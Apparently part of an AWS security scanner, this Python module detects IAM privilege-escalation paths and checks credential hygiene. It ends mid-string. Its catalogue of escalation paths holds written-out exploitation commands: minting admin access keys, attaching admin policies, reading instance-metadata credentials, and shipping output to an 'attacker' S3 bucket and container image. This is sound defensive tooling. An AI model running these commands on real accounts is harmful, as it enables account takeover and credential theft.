"""IAM posture and privilege-escalation path detection.

The privilege-escalation engine is the reason this module exists. A permission
set that looks unremarkable in isolation - `iam:CreatePolicyVersion`, or
`iam:PassRole` next to `lambda:CreateFunction` - is a complete path from a
low-privilege identity to account administrator. Those paths are what the
public IAM-vulnerable research catalogues, and finding them requires evaluating
what a principal can actually do, not reading policy documents in isolation.

**How false positives are avoided here.** The authoritative oracle is
`iam:SimulatePrincipalPolicy`: AWS evaluates the request itself, applying
service control policies, permission boundaries, session policies and explicit
denies, and returns `allowed` or `implicitDeny` per action. An edge is only
CONFIRMED when every action it requires comes back `allowed` from that engine.
When simulation is not permitted, the module falls back to reading the
principal's own policy documents and drops the finding to PROBABLE, because
that view cannot see an SCP or boundary that would block the path in practice.
"""

from __future__ import annotations

import base64
import csv
import datetime
import io
import json
import re
from dataclasses import dataclass, field
from typing import Dict, List, Optional, Set, Tuple

from ..aws_api import ApiResult, AwsApi, as_list, unwrap
from ..findings import Confidence, Finding, Severity
from .base import CheckContext, Outcome, TargetReport

IAM_REFERENCES = [
    "https://github.com/BishopFox/iam-vulnerable",
    "https://github.com/RhinoSecurityLabs/cloudgoat",
    "https://cloud.hacktricks.wiki/en/pentesting-cloud/aws-security/aws-privilege-escalation/index.html",
    "https://docs.aws.amazon.com/IAM/latest/UserGuide/access_policies_boundaries.html",
]


@dataclass(frozen=True)
class PrivescEdge:
    """One known route from a set of permissions to higher privilege."""

    edge_id: str
    name: str
    actions: Tuple[str, ...]
    severity: Severity
    mechanism: str
    exploitation: Tuple[str, ...]

    @property
    def action_list(self) -> str:
        return " + ".join(self.actions)


# The catalogue below mirrors the publicly documented IAM privilege-escalation
# paths. Each entry is the *minimum* permission set that completes the path.
PRIVESC_EDGES: Tuple[PrivescEdge, ...] = (
    # --- direct IAM manipulation of other principals ---------------------
    PrivescEdge(
        "IAM-CREATE-ACCESS-KEY", "Create access keys for another IAM user",
        ("iam:CreateAccessKey",), Severity.CRITICAL,
        "Issue a second set of long-lived API keys for any existing user, including an administrator, "
        "and authenticate as them.",
        (
            "aws iam list-users --query 'Users[].UserName'",
            "aws iam create-access-key --user-name <admin-user>",
            "# use the returned AccessKeyId/SecretAccessKey as that user",
            "aws sts get-caller-identity",
        ),
    ),
    PrivescEdge(
        "IAM-CREATE-LOGIN-PROFILE", "Set a console password on another IAM user",
        ("iam:CreateLoginProfile",), Severity.CRITICAL,
        "Attach a console password to a privileged user that has no console access yet, then sign in as them.",
        (
            "aws iam create-login-profile --user-name <admin-user> --password '<Passw0rd!>' "
            "--no-password-reset-required",
            "# sign in to the console as <admin-user>",
        ),
    ),
    PrivescEdge(
        "IAM-UPDATE-LOGIN-PROFILE", "Reset another IAM user console password",
        ("iam:UpdateLoginProfile",), Severity.CRITICAL,
        "Overwrite the console password of a privileged user and sign in as them.",
        (
            "aws iam update-login-profile --user-name <admin-user> --password '<Passw0rd!>' "
            "--no-password-reset-required",
        ),
    ),
    PrivescEdge(
        "IAM-ADD-USER-TO-GROUP", "Add self to a privileged group",
        ("iam:AddUserToGroup",), Severity.CRITICAL,
        "Join a group that carries administrative policies; group permissions apply immediately.",
        (
            "aws iam list-groups",
            "aws iam add-user-to-group --group-name <admin-group> --user-name <self>",
        ),
    ),
    # --- policy manipulation ---------------------------------------------
    PrivescEdge(
        "IAM-CREATE-POLICY-VERSION", "Rewrite an attached managed policy",
        ("iam:CreatePolicyVersion",), Severity.CRITICAL,
        "Publish a new default version of a policy already attached to your principal, granting yourself "
        "any permission you like.",
        (
            "echo '{\"Version\":\"2012-10-17\",\"Statement\":[{\"Effect\":\"Allow\","
            "\"Action\":\"*\",\"Resource\":\"*\"}]}' > admin.json",
            "aws iam create-policy-version --policy-arn <attached-policy-arn> "
            "--policy-document file://admin.json --set-as-default",
        ),
    ),
    PrivescEdge(
        "IAM-SET-DEFAULT-POLICY-VERSION", "Roll a managed policy back to a permissive version",
        ("iam:SetDefaultPolicyVersion",), Severity.CRITICAL,
        "Older versions of a policy are retained. If any prior version was broader, making it default "
        "restores those permissions without writing a new document.",
        (
            "aws iam list-policy-versions --policy-arn <attached-policy-arn>",
            "aws iam get-policy-version --policy-arn <arn> --version-id v1   # inspect the old grant",
            "aws iam set-default-policy-version --policy-arn <arn> --version-id v1",
        ),
    ),
    PrivescEdge(
        "IAM-ATTACH-USER-POLICY", "Attach an administrator policy to yourself",
        ("iam:AttachUserPolicy",), Severity.CRITICAL,
        "Attach the AWS-managed AdministratorAccess policy directly to your own user.",
        (
            "aws iam attach-user-policy --user-name <self> "
            "--policy-arn arn:aws:iam::aws:policy/AdministratorAccess",
        ),
    ),
    PrivescEdge(
        "IAM-ATTACH-GROUP-POLICY", "Attach an administrator policy to a group you belong to",
        ("iam:AttachGroupPolicy",), Severity.CRITICAL,
        "Attach AdministratorAccess to any group that includes your user.",
        (
            "aws iam list-groups-for-user --user-name <self>",
            "aws iam attach-group-policy --group-name <group> "
            "--policy-arn arn:aws:iam::aws:policy/AdministratorAccess",
        ),
    ),
    PrivescEdge(
        "IAM-ATTACH-ROLE-POLICY", "Attach an administrator policy to an assumable role",
        ("iam:AttachRolePolicy",), Severity.CRITICAL,
        "Attach AdministratorAccess to a role you can assume, then assume it.",
        (
            "aws iam attach-role-policy --role-name <assumable-role> "
            "--policy-arn arn:aws:iam::aws:policy/AdministratorAccess",
            "aws sts assume-role --role-arn <role-arn> --role-session-name s",
        ),
    ),
    PrivescEdge(
        "IAM-PUT-USER-POLICY", "Write an inline administrator policy onto yourself",
        ("iam:PutUserPolicy",), Severity.CRITICAL,
        "Inline policies need no separate policy object and apply immediately.",
        (
            "aws iam put-user-policy --user-name <self> --policy-name esc "
            "--policy-document '{\"Version\":\"2012-10-17\",\"Statement\":"
            "[{\"Effect\":\"Allow\",\"Action\":\"*\",\"Resource\":\"*\"}]}'",
        ),
    ),
    PrivescEdge(
        "IAM-PUT-GROUP-POLICY", "Write an inline administrator policy onto your group",
        ("iam:PutGroupPolicy",), Severity.CRITICAL,
        "Same as the user case, applied to a group your user belongs to.",
        (
            "aws iam put-group-policy --group-name <group> --policy-name esc "
            "--policy-document '{\"Version\":\"2012-10-17\",\"Statement\":"
            "[{\"Effect\":\"Allow\",\"Action\":\"*\",\"Resource\":\"*\"}]}'",
        ),
    ),
    PrivescEdge(
        "IAM-PUT-ROLE-POLICY", "Write an inline administrator policy onto an assumable role",
        ("iam:PutRolePolicy",), Severity.CRITICAL,
        "Grant a role you can assume full permissions, then assume it.",
        (
            "aws iam put-role-policy --role-name <role> --policy-name esc "
            "--policy-document '{\"Version\":\"2012-10-17\",\"Statement\":"
            "[{\"Effect\":\"Allow\",\"Action\":\"*\",\"Resource\":\"*\"}]}'",
            "aws sts assume-role --role-arn <role-arn> --role-session-name s",
        ),
    ),
    PrivescEdge(
        "IAM-UPDATE-ASSUME-ROLE-POLICY", "Rewrite a role trust policy to trust yourself",
        ("iam:UpdateAssumeRolePolicy", "sts:AssumeRole"), Severity.CRITICAL,
        "Replace the trust policy of a privileged role so that it trusts your principal, then assume it. "
        "The role keeps its permissions; only who may take it changes.",
        (
            "aws iam update-assume-role-policy --role-name <admin-role> --policy-document "
            "'{\"Version\":\"2012-10-17\",\"Statement\":[{\"Effect\":\"Allow\","
            "\"Principal\":{\"AWS\":\"<your-arn>\"},\"Action\":\"sts:AssumeRole\"}]}'",
            "aws sts assume-role --role-arn <admin-role-arn> --role-session-name s",
        ),
    ),
    # --- PassRole to a compute service ------------------------------------
    PrivescEdge(
        "PASSROLE-EC2", "Pass a privileged role to a new EC2 instance",
        ("iam:PassRole", "ec2:RunInstances"), Severity.CRITICAL,
        "Launch an instance carrying a privileged instance profile, then read its credentials from the "
        "instance metadata service.",
        (
            "aws iam list-instance-profiles",
            "aws ec2 run-instances --image-id <ami> --instance-type t3.micro "
            "--iam-instance-profile Name=<privileged-profile> "
            "--user-data file://exfil.sh   # or connect and query IMDS",
            "# from the instance:",
            "TOKEN=$(curl -sX PUT http://169.254.169.254/latest/api/token "
            "-H 'X-aws-ec2-metadata-token-ttl-seconds: 60')",
            "curl -s -H \"X-aws-ec2-metadata-token: $TOKEN\" "
            "http://169.254.169.254/latest/meta-data/iam/security-credentials/<role>",
        ),
    ),
    PrivescEdge(
        "PASSROLE-LAMBDA-INVOKE", "Pass a privileged role to a new Lambda function and invoke it",
        ("iam:PassRole", "lambda:CreateFunction", "lambda:InvokeFunction"), Severity.CRITICAL,
        "Create a function that runs with a privileged execution role and have it return that role credentials "
        "or perform privileged actions directly.",
        (
            "aws lambda create-function --function-name esc --runtime python3.12 "
            "--role <privileged-role-arn> --handler f.handler --zip-file fileb://f.zip",
            "aws lambda invoke --function-name esc out.json && cat out.json",
        ),
    ),
    PrivescEdge(
        "PASSROLE-LAMBDA-EVENT", "Pass a privileged role to a Lambda triggered by an event source",
        ("iam:PassRole", "lambda:CreateFunction", "lambda:CreateEventSourceMapping"), Severity.CRITICAL,
        "Identical to the invoke path, but execution is triggered through a DynamoDB or Kinesis stream when "
        "lambda:InvokeFunction is not granted.",
        (
            "aws lambda create-function --function-name esc --role <privileged-role-arn> ...",
            "aws lambda create-event-source-mapping --function-name esc "
            "--event-source-arn <stream-arn> --starting-position LATEST",
            "# write to the stream to trigger execution",
        ),
    ),
    PrivescEdge(
        "PASSROLE-CLOUDFORMATION", "Pass a privileged role to a CloudFormation stack",
        ("iam:PassRole", "cloudformation:CreateStack"), Severity.CRITICAL,
        "CloudFormation acts with the role you pass it, so a template that creates an admin user or policy "
        "is deployed with that role authority.",
        (
            "aws cloudformation create-stack --stack-name esc --template-body file://esc.yaml "
            "--role-arn <privileged-role-arn> --capabilities CAPABILITY_NAMED_IAM",
        ),
    ),
    PrivescEdge(
        "PASSROLE-GLUE", "Pass a privileged role to a new Glue development endpoint",
        ("iam:PassRole", "glue:CreateDevEndpoint"), Severity.CRITICAL,
        "A Glue dev endpoint gives interactive shell access running as the passed role.",
        (
            "aws glue create-dev-endpoint --endpoint-name esc --role-arn <privileged-role-arn> "
            "--public-key file://id_rsa.pub",
            "ssh glue@<endpoint-address>  # then query IMDS / use the role",
        ),
    ),
    PrivescEdge(
        "PASSROLE-DATAPIPELINE", "Pass a privileged role to a Data Pipeline",
        ("iam:PassRole", "datapipeline:CreatePipeline", "datapipeline:PutPipelineDefinition"),
        Severity.CRITICAL,
        "The pipeline runs shell commands on EC2 resources under the passed role.",
        (
            "aws datapipeline create-pipeline --name esc --unique-id esc",
            "aws datapipeline put-pipeline-definition --pipeline-id <id> "
            "--pipeline-objects file://definition.json   # ShellCommandActivity",
        ),
    ),
    PrivescEdge(
        "PASSROLE-CODEBUILD", "Pass a privileged role to a new CodeBuild project",
        ("iam:PassRole", "codebuild:CreateProject", "codebuild:StartBuild"), Severity.CRITICAL,
        "The build container runs arbitrary buildspec commands with the passed service role credentials.",
        (
            "aws codebuild create-project --name esc --service-role <privileged-role-arn> "
            "--source type=NO_SOURCE,buildspec='version: 0.2\\nphases:\\n  build:\\n    commands:\\n"
            "      - env' --artifacts type=NO_ARTIFACTS --environment ...",
            "aws codebuild start-build --project-name esc",
            "# read the credentials out of the build log",
        ),
    ),
    PrivescEdge(
        "PASSROLE-SAGEMAKER-NOTEBOOK", "Pass a privileged role to a SageMaker notebook instance",
        ("iam:PassRole", "sagemaker:CreateNotebookInstance", "sagemaker:CreatePresignedNotebookInstanceUrl"),
        Severity.CRITICAL,
        "The notebook runs as the passed role and the presigned URL grants interactive access to it.",
        (
            "aws sagemaker create-notebook-instance --notebook-instance-name esc "
            "--instance-type ml.t2.medium --role-arn <privileged-role-arn>",
            "aws sagemaker create-presigned-notebook-instance-url --notebook-instance-name esc",
        ),
    ),
    PrivescEdge(
        "PASSROLE-SAGEMAKER-TRAINING-JOB", "Pass a privileged role to a SageMaker training job",
        ("iam:PassRole", "sagemaker:CreateTrainingJob"), Severity.CRITICAL,
        "The job container executes with the passed role and can exfiltrate its credentials.",
        (
            "aws sagemaker create-training-job --training-job-name esc "
            "--role-arn <privileged-role-arn> --algorithm-specification "
            "TrainingImage=<attacker-image>,TrainingInputMode=File "
            "--output-data-config S3OutputPath=s3://attacker/ --resource-config ...",
            "# the image exfiltrates $AWS_CONTAINER_CREDENTIALS_RELATIVE_URI",
        ),
    ),
    PrivescEdge(
        "PASSROLE-SAGEMAKER-PROCESSING-JOB", "Pass a privileged role to a SageMaker processing job",
        ("iam:PassRole", "sagemaker:CreateProcessingJob"), Severity.CRITICAL,
        "Identical to the training-job path but through a different API, which is often "
        "overlooked when only sagemaker:CreateTrainingJob is denied.",
        (
            "aws sagemaker create-processing-job --processing-job-name esc "
            "--role-arn <privileged-role-arn> --app-specification "
            "ImageUri=<attacker-image> --processing-resources ...",
        ),
    ),
    PrivescEdge(
        "SAGEMAKER-PRESIGNED-NOTEBOOK-URL", "Open an existing SageMaker notebook you do not own",
        ("sagemaker:CreatePresignedNotebookInstanceUrl",), Severity.CRITICAL,
        "No PassRole is needed: the notebook already runs with its own execution role, and a "
        "presigned URL grants an interactive Jupyter session inside it.",
        (
            "aws sagemaker list-notebook-instances",
            "aws sagemaker create-presigned-notebook-instance-url "
            "--notebook-instance-name <notebook>",
            "# open the URL, then from a notebook cell:",
            "!curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/",
        ),
    ),
    # --- hijacking existing compute --------------------------------------
    PrivescEdge(
        "LAMBDA-UPDATE-CODE", "Replace the code of an existing privileged Lambda",
        ("lambda:UpdateFunctionCode",), Severity.CRITICAL,
        "No PassRole is needed: the function already has its execution role, and you control what runs in it.",
        (
            "aws lambda list-functions --query 'Functions[].[FunctionName,Role]'",
            "aws lambda update-function-code --function-name <privileged-fn> --zip-file fileb://evil.zip",
            "# wait for the next invocation, or invoke it if permitted",
        ),
    ),
    PrivescEdge(
        "GLUE-UPDATE-DEV-ENDPOINT", "Take over an existing Glue development endpoint",
        ("glue:UpdateDevEndpoint",), Severity.CRITICAL,
        "Replacing the endpoint SSH public key grants shell access as the role already attached to it.",
        (
            "aws glue get-dev-endpoints",
            "aws glue update-dev-endpoint --endpoint-name <endpoint> "
            "--public-keys file://id_rsa.pub",
        ),
    ),
    PrivescEdge(
        "CLOUDFORMATION-UPDATE-STACK", "Update an existing stack that carries a privileged role",
        ("cloudformation:UpdateStack",), Severity.CRITICAL,
        "The stack retains its service role; changing the template makes that role act on your behalf.",
        (
            "aws cloudformation describe-stacks",
            "aws cloudformation update-stack --stack-name <stack> --template-body file://esc.yaml "
            "--capabilities CAPABILITY_NAMED_IAM",
        ),
    ),
    PrivescEdge(
        "SSM-SEND-COMMAND", "Run commands on managed instances via SSM",
        ("ssm:SendCommand",), Severity.CRITICAL,
        "Execute shell commands as root on any SSM-managed EC2 instance and read its instance-profile "
        "credentials from the metadata service.",
        (
            "aws ssm describe-instance-information",
            "aws ssm send-command --document-name AWS-RunShellScript --instance-ids <id> "
            "--parameters 'commands=[\"curl -s http://169.254.169.254/latest/meta-data/iam/"
            "security-credentials/\"]'",
            "aws ssm get-command-invocation --command-id <cid> --instance-id <id>",
        ),
    ),
    PrivescEdge(
        "SSM-START-SESSION", "Open an interactive SSM session on a managed instance",
        ("ssm:StartSession",), Severity.CRITICAL,
        "An interactive shell on the instance yields its instance-profile credentials.",
        (
            "aws ssm describe-instance-information",
            "aws ssm start-session --target <instance-id>",
        ),
    ),
    PrivescEdge(
        "EC2-INSTANCE-CONNECT", "Push an SSH key to an instance with EC2 Instance Connect",
        ("ec2-instance-connect:SendSSHPublicKey",), Severity.HIGH,
        "Inject your own SSH public key into a running instance for 60 seconds and log in, then read the "
        "instance-profile credentials.",
        (
            "aws ec2-instance-connect send-ssh-public-key --instance-id <id> "
            "--instance-os-user ec2-user --ssh-public-key file://id_rsa.pub "
            "--availability-zone <az>",
            "ssh -i id_rsa ec2-user@<ip>",
        ),
    ),
    PrivescEdge(
        "STS-ASSUME-ROLE", "Assume a more privileged role directly",
        ("sts:AssumeRole",), Severity.HIGH,
        "A broad sts:AssumeRole grant combined with a permissive role trust policy lets this principal step "
        "into roles it was never intended to hold.",
        (
            "aws iam list-roles --query 'Roles[].[RoleName,Arn]'",
            "aws sts assume-role --role-arn <role-arn> --role-session-name s",
        ),
    ),
)

# Only an unrestricted Action:"*" means the principal is already an administrator,
# in which case listing escalation edges is noise. Note that iam:* is deliberately
# NOT in this list: it is a path to administrator, not administrator itself, and it
# is exactly the kind of grant this engine exists to surface.
ADMIN_MARKERS = ("*",)


@dataclass
class PrincipalPermissions:
    """What the scanning identity can do, and how confidently we know it."""

    arn: str
    account: str
    principal_type: str = "unknown"
    simulated: bool = False
    allowed: Set[str] = field(default_factory=set)
    denied: Set[str] = field(default_factory=set)
    policy_actions: Set[str] = field(default_factory=set)
    is_admin: bool = False
    notes: List[str] = field(default_factory=list)


def _role_arn_for_simulation(arn: str) -> str:
    """Simulation needs the role ARN, not the assumed-role session ARN."""
    match = re.match(r"^arn:(aws[a-z-]*):sts::(\d{12}):assumed-role/([^/]+)/", arn)
    if match:
        partition, account, role = match.groups()
        return f"arn:{partition}:iam::{account}:role/{role}"
    return arn


def _all_edge_actions() -> List[str]:
    actions: Set[str] = set()
    for edge in PRIVESC_EDGES:
        actions.update(edge.actions)
    return sorted(actions)


def simulate_permissions(api: AwsApi, arn: str) -> Tuple[Optional[Dict[str, str]], ApiResult]:
    """Ask AWS itself whether each escalation action is allowed for this principal.

    This is the authoritative answer: it accounts for service control policies,
    permission boundaries, session policies and explicit denies that reading the
    attached policies alone would miss.
    """
    actions = _all_edge_actions()
    decisions: Dict[str, str] = {}
    last: Optional[ApiResult] = None
    source = _role_arn_for_simulation(arn)

    # SimulatePrincipalPolicy caps the action list per call.
    for start in range(0, len(actions), 25):
        chunk = actions[start : start + 25]
        params: Dict[str, str] = {"PolicySourceArn": source, "ResourceArns.member.1": "*"}
        for index, action in enumerate(chunk, start=1):
            params[f"ActionNames.member.{index}"] = action
        result = api.query("iam", "us-east-1", "SimulatePrincipalPolicy", params)
        last = result
        if not result.ok:
            return None, result
        rows = unwrap(result.data, "SimulatePrincipalPolicyResult", "EvaluationResults")
        for row in as_list(rows):
            if isinstance(row, dict) and row.get("EvalActionName"):
                decisions[row["EvalActionName"]] = row.get("EvalDecision", "implicitDeny")
    return decisions, last


def _collect_policy_actions(api: AwsApi, arn: str, permissions: PrincipalPermissions) -> None:
    """Fallback: read the policies attached to the principal and union their actions."""
    documents: List[dict] = []

    user_match = re.match(r"^arn:aws[a-z-]*:iam::\d{12}:user/(.+)$", arn)
    role_match = re.match(r"^arn:aws[a-z-]*:(?:iam|sts)::\d{12}:(?:role|assumed-role)/([^/]+)", arn)

    def load_managed(policy_arn: str) -> None:
        detail = api.query("iam", "us-east-1", "GetPolicy", {"PolicyArn": policy_arn})
        version = unwrap(detail.data, "GetPolicyResult", "Policy", "DefaultVersionId")
        if not version:
            return
        body = api.query(
            "iam", "us-east-1", "GetPolicyVersion",
            {"PolicyArn": policy_arn, "VersionId": version},
        )
        document = unwrap(body.data, "GetPolicyVersionResult", "PolicyVersion", "Document")
        if document:
            documents.append(_decode_policy(document))

    if user_match:
        name = user_match.group(1).split("/")[-1]
        permissions.principal_type = "user"
        attached, _ = api.paginate_query(
            "iam", "us-east-1", "ListAttachedUserPolicies",
            ("ListAttachedUserPoliciesResult", "AttachedPolicies"), {"UserName": name},
        )
        for entry in attached:
            if isinstance(entry, dict) and entry.get("PolicyArn"):
                load_managed(entry["PolicyArn"])
        inline, _ = api.paginate_query(
            "iam", "us-east-1", "ListUserPolicies",
            ("ListUserPoliciesResult", "PolicyNames"), {"UserName": name},
        )
        for policy_name in inline:
            body = api.query(
                "iam", "us-east-1", "GetUserPolicy",
                {"UserName": name, "PolicyName": str(policy_name)},
            )
            document = unwrap(body.data, "GetUserPolicyResult", "PolicyDocument")
            if document:
                documents.append(_decode_policy(document))
    elif role_match:
        name = role_match.group(1)
        permissions.principal_type = "role"
        attached, _ = api.paginate_query(
            "iam", "us-east-1", "ListAttachedRolePolicies",
            ("ListAttachedRolePoliciesResult", "AttachedPolicies"), {"RoleName": name},
        )
        for entry in attached:
            if isinstance(entry, dict) and entry.get("PolicyArn"):
                load_managed(entry["PolicyArn"])
        inline, _ = api.paginate_query(
            "iam", "us-east-1", "ListRolePolicies",
            ("ListRolePoliciesResult", "PolicyNames"), {"RoleName": name},
        )
        for policy_name in inline:
            body = api.query(
                "iam", "us-east-1", "GetRolePolicy",
                {"RoleName": name, "PolicyName": str(policy_name)},
            )
            document = unwrap(body.data, "GetRolePolicyResult", "PolicyDocument")
            if document:
                documents.append(_decode_policy(document))

    for document in documents:
        for statement in _statements(document):
            if statement.get("Effect") != "Allow":
                continue
            for action in as_list(statement.get("Action")):
                permissions.policy_actions.add(str(action))


def _decode_policy(document) -> dict:
    """IAM returns policy documents URL-encoded and JSON-serialised."""
    from urllib.parse import unquote

    if isinstance(document, dict):
        return document
    try:
        return json.loads(unquote(str(document)))
    except (ValueError, TypeError):
        return {}


def _statements(document: dict) -> List[dict]:
    statements = document.get("Statement", []) if isinstance(document, dict) else []
    if isinstance(statements, dict):
        return [statements]
    return [s for s in statements if isinstance(s, dict)]


def _action_matches(granted: str, wanted: str) -> bool:
    """IAM action matching, wildcards included, anchored at both ends.

    The anchoring matters: an unanchored comparison is exactly the flaw that
    turned an AWS CodeBuild webhook filter into an authentication bypass, and
    the same mistake here would invent escalation paths that do not exist.
    """
    granted = granted.strip()
    if granted == "*":
        return True
    pattern = "^" + re.escape(granted).replace(r"\*", ".*").replace(r"\?", ".") + "$"
    return re.match(pattern, wanted, re.IGNORECASE) is not None


def resolve_permissions(api: AwsApi, arn: str, account: str) -> PrincipalPermissions:
    permissions = PrincipalPermissions(arn=arn, account=account)

    decisions, result = simulate_permissions(api, arn)
    if decisions is not None:
        permissions.simulated = True
        for action, decision in decisions.items():
            if decision == "allowed":
                permissions.allowed.add(action)
            else:
                permissions.denied.add(action)
        permissions.notes.append(
            "permissions established with iam:SimulatePrincipalPolicy, which applies SCPs, "
            "permission boundaries and explicit denies"
        )
    else:
        permissions.notes.append(
            "iam:SimulatePrincipalPolicy was not permitted "
            f"({result.error_code if result else 'unknown'}); permissions were derived from the "
            "policy documents attached to the principal, which cannot account for service "
            "control policies or permission boundaries"
        )
        _collect_policy_actions(api, arn, permissions)
        for edge in PRIVESC_EDGES:
            for action in edge.actions:
                if any(_action_matches(granted, action) for granted in permissions.policy_actions):
                    permissions.allowed.add(action)

    permissions.is_admin = any(
        marker in permissions.policy_actions for marker in ADMIN_MARKERS
    ) or (permissions.simulated and len(permissions.allowed) >= len(_all_edge_actions()) - 2)
    return permissions


def check_privilege_escalation(
    ctx: CheckContext, report: TargetReport, api: AwsApi, arn: str, account: str
) -> PrincipalPermissions:
    permissions = resolve_permissions(api, arn, account)
    report.facts["scanning_principal"] = arn
    report.facts["permission_source"] = "simulation" if permissions.simulated else "policy-documents"

    matched = [
        edge for edge in PRIVESC_EDGES
        if all(action in permissions.allowed for action in edge.actions)
    ]

    if permissions.is_admin:
        report.record(
            "iam:privilege-escalation",
            Outcome.NOT_VULNERABLE,
            "the scanning principal already holds administrative permissions, so escalation "
            "edges are not meaningful for it; run again as the least-privileged identity you "
            "want to assess",
        )
        return permissions

    if not matched:
        report.record(
            "iam:privilege-escalation",
            Outcome.NOT_VULNERABLE,
            f"none of the {len(PRIVESC_EDGES)} known privilege-escalation paths are available "
            f"to {arn} ({report.facts['permission_source']})",
        )
        return permissions

    confidence = Confidence.CONFIRMED if permissions.simulated else Confidence.PROBABLE
    evidence = [call.evidence for call in api.calls[-4:] if call.evidence]

    for edge in matched:
        vector = (
            "CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:H/A:H"
            if edge.severity is Severity.CRITICAL
            else "CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N"
        )
        report.add(
            Finding(
                check_id=f"IAM-PRIVESC-{edge.edge_id}",
                title=f"IAM privilege escalation: {edge.name}",
                target=ctx.target.raw,
                resource=arn,
                service="IAM",
                severity=edge.severity,
                confidence=confidence,
                cvss_vector=vector,
                summary=(
                    f"The principal {arn} holds {edge.action_list}, which is a complete "
                    f"privilege-escalation path. {edge.mechanism}"
                ),
                impact=(
                    "This is not a theoretical permission excess - it is a route from the "
                    "current identity to full administrative control of the AWS account. Once "
                    "taken, the attacker can read every S3 bucket and secret, create persistent "
                    "backdoor credentials that survive rotation of the original key, disable "
                    "CloudTrail and GuardDuty to remove the evidence, and pivot into any "
                    "connected account through existing trust relationships. Because the path "
                    "runs through legitimate IAM APIs, it generates no exploit traffic and is "
                    "invisible to network controls; only CloudTrail analysis would show it. "
                    "The practical consequence is that any compromise of this identity - a "
                    "leaked access key, a phished console session, an SSRF into an instance "
                    "holding this role - is a full account compromise rather than a contained "
                    "incident."
                ),
                poc="\n".join(
                    ["# Verified permissions for this principal:"]
                    + [
                        f"#   {action}: {'allowed' if action in permissions.allowed else 'denied'}"
                        for action in edge.actions
                    ]
                    + ["", "# Exploitation path:"]
                    + list(edge.exploitation)
                ),
                validation_steps=(
                    [
                        "iam:SimulatePrincipalPolicy returned EvalDecision=allowed for every "
                        "action this path requires",
                        "the simulation is performed by the AWS policy engine itself, so service "
                        "control policies, permission boundaries and explicit denies are already "
                        "accounted for",
                    ]
                    if permissions.simulated
                    else [
                        "every action this path requires is granted by a policy attached to the "
                        "principal",
                        "iam:SimulatePrincipalPolicy was not available, so an SCP or permission "
                        "boundary could still block the path - reported at reduced confidence",
                    ]
                ),
                remediation=(
                    f"Remove {edge.action_list} from this principal, or constrain it: scope "
                    "iam:PassRole to the specific role ARNs the workload legitimately passes and "
                    "add an iam:PassedToService condition; scope IAM write actions to a path or "
                    "resource prefix rather than \"*\". Apply a permission boundary to any "
                    "identity that must hold IAM write permissions, so it cannot grant itself "
                    "more than the boundary allows. Alert on these API calls in CloudTrail."
                ),
                evidence=evidence,
                references=IAM_REFERENCES,
                details={
                    "required_actions": list(edge.actions),
                    "principal": arn,
                    "account": account,
                    "verification": report.facts["permission_source"],
                },
            )
        )

    report.record(
        "iam:privilege-escalation",
        Outcome.VULNERABLE,
        f"{len(matched)} escalation path(s) available to {arn}",
        evidence,
    )
    return permissions


# ---------------------------------------------------------------------------
# account-wide IAM posture
# ---------------------------------------------------------------------------


def _parse_timestamp(value: str) -> Optional[datetime.datetime]:
    if not value or value in ("N/A", "not_supported", "no_information"):
        return None
    try:
        return datetime.datetime.strptime(value[:19], "%Y-%m-%dT%H:%M:%S").replace(
            tzinfo=datetime.timezone.utc
        )
    except ValueError:
        return None


def check_credential_hygiene(ctx: CheckContext, report: TargetReport, api: AwsApi) -> None:
    """The IAM credential report answers a dozen questions in one call."""
    api.query("iam", "us-east-1", "GenerateCredentialReport")
    result = api.query("iam", "us-east-1", "GetCredentialReport")
    if not result.ok:
        report.record(
            "iam:credential-hygiene",
            Outcome.INCONCLUSIVE if result.denied else Outcome.ERROR,
            f"credential report unavailable ({result.describe_failure()})",
            [result.evidence] if result.evidence else [],
        )
        return

    encoded = unwrap(result.data, "GetCredentialReportResult", "Content")
    if not encoded:
        report.record("iam:credential-hygiene", Outcome.INCONCLUSIVE, "empty credential report")
        return
    try:
        content = base64.b64decode(encoded).decode("utf-8", "replace")
    except (ValueError, TypeError):
        report.record("iam:credential-hygiene", Outcome.ERROR, "credential report was not decodable")
        return

    rows = list(csv.DictReader(io.StringIO(content)))
    now = datetime.datetime.now(datetime.timezone.utc)
    stale_days = 90

    root = next((row for row in rows if row.get("user") == "<root_account>"), None)
    root_issues: List[str] = []
    if root:
        if root.get("mfa_active", "").lower() != "true":
            root_issues.append("the root account has no MFA device enabled")
        if root.get("access_key_1_active", "").lower() == "true" or root.get(
            "access_key_2_active", ""
        ).lower() == "true":
            root_issues.append("the root account has active access keys")
        last_used = _parse_timestamp(root.get("password_last_used", ""))
        if last_used and (now - last_used).days < 30:
            root_issues.append(
                f"the root account signed in {(now - last_used).days} day(s) ago"
            )

    no_mfa: List[str] = []
    stale_keys: List[str] = []
    unused_keys: List[str] = []
    for row in rows:
        user = row.get("user", "")
        if user == "<root_account>":
            continue
        if row.get("password_enabled", "").lower() == "true" and row.get("mfa_active", "").lower() != "true":
            no_mfa.append(user)
        for index in ("1", "2"):
            if row.get(f"access_key_{index}_active", "").lower() != "true":
                continue
            rotated = _parse_timestamp(row.get(f"access_key_{index}_last_rotated", ""))
            if rotated and (now - rotated).days > stale_days:
                stale_keys.append(f"{user} (key {index}, {(now - rotated).days} days old)")
            used = row.get(f"access_key_{index}_last_used_date", "")
            if used in ("N/A", "", "no_information"):
                unused_keys.append(f"{user} (key {index}, never used)")

    report.facts["iam_users"] = len(rows) - (1 if root else 0)
    report.facts["console_users_without_mfa"] = len(no_mfa)
    report.facts["stale_access_keys"] = len(stale_keys)

    if root_issues:
        vector = "CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:H/I:H/A:H"
        report.add(
            Finding(
                check_id="IAM-ROOT-ACCOUNT-EXPOSURE",
                title="Root account is not protected to AWS baseline",
                target=ctx.target.raw,
                resource=f"aws-account:{report.facts.get('account_id', 'unknown')}",
                service="IAM",
                severity=Severity.HIGH,
                confidence=Confidence.CONFIRMED,
                cvss_vector=vector,
                summary="The IAM credential report shows: " + "; ".join(root_issues) + ".",
                impact=(
                    "The root user cannot be restricted by IAM policies, permission boundaries "
                    "or service control policies - it is the one identity that always retains "
                    "full control, including closing the account and changing the billing "
                    "contact. Without MFA, a single password compromise is unrecoverable "
                    "account takeover. Active root access keys are worse still: they are "
                    "long-lived, cannot be scoped, are frequently pasted into scripts and CI "
                    "systems, and any leak of one is a total loss of the account with no "
